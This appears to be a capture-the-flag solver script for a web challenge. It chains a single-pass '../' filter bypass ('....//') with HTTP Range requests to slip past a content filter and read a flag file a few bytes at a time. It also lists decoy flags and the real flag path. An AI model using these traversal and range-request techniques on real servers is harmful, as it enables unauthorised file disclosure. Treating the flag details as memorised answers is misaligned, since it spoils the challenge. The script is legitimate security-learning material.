#!/usr/bin/env python3
"""
Another Baby Web -- solver.

Two bugs chained:
  1. The path filter does `user_path.replace("../", "")` exactly once, so
     `....//` collapses to `../` *after* filtering -> directory traversal.
  2. `send_file(conditional=True)` honours the HTTP Range header before the
     app scans the body for the blocked substrings (b"ASIS", b"lib"), so we
     read blocked files a few bytes at a time.

The real flag lives in a random directory whose name we recover from the
Ubuntu plocate database (/var/lib/plocate/plocate.db), which indexes files
even though the endpoint refuses directory listings.
"""
import base64
import requests

BASE_URL = "http://REDACTED"  # challenge URL


def read_small_chunks(path, limit=1000):
    """Read a blocked file 3 bytes at a time via Range requests."""
    output = bytearray()
    for offset in range(0, limit, 3):
        response = requests.get(
            f"{BASE_URL}/inspect",
            params={"path": path},
            headers={"Range": f"bytes={offset}-{offset + 2}"},
            timeout=10,
        )
        if response.status_code != 200:
            break
        chunk = base64.b64decode(response.json()["content"])
        output.extend(chunk)
        if len(chunk) < 3:
            break
    return bytes(output)


if __name__ == "__main__":
    # Decoys (both fake):
    #   /....//flag.txt        -> ASIS{an0ther_FAK3_FLAG_:)}
    #   /flag.txt (as above), /app/flag.txt -> ASIS{FAKE_FLAG_:)}
    #
    # Real flag path recovered from plocate.db:
    #   /app/811dd3cd18605ed6761d0466f47023d4/flag.txt
    # (ordinary paths resolve below /app, so we pass the tail only)
    flag = read_small_chunks("/811dd3cd18605ed6761d0466f47023d4/flag.txt")
    print(flag.decode())
